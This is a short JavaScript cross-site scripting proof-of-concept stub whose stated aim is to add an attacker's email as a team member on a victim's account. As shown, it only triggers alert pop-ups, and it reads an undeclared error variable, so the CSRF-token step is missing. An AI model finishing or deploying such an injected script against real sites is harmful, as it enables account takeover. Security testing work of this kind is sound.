// XSS PoC - Add Team Member (with duplicate execution prevention)
(async function() {
    // Prevent duplicate execution
    if (window.__pocExecuted) return;
    window.__pocExecuted = true;
    
    const attackerEmail = "bbbbtest@btest.com";
    const firstName = "LEOS";
    const lastName = "SECOND";
    
    try {
        // Fetch page to extract CSRF token
        alert('POP UP from XSS1 ' + error.message);
                 
    } catch (error) {
        alert('POP UP from XSS2 ' + error.message);
    }
})();
